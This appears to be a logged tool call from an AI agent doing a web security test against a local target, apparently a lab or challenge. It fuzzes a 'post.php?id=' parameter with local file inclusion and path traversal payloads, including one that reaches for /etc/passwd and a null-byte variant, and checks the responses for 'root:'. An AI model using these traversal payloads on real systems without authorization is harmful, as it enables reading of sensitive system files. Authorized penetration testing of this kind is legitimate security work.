# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":600,"max-requests":10,"regexp-match":"Post not found|About|root:","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["....//about.php","....//about.php/../../etc/passwd","..././about.php","..\\about.php","....//....//about.php","about.php/../about.php","...//about.php",".//about.php","....//about.php.","....//about.php%00"]}},"identifier":"lfi_discriminate_strip_vs_basename"}
```

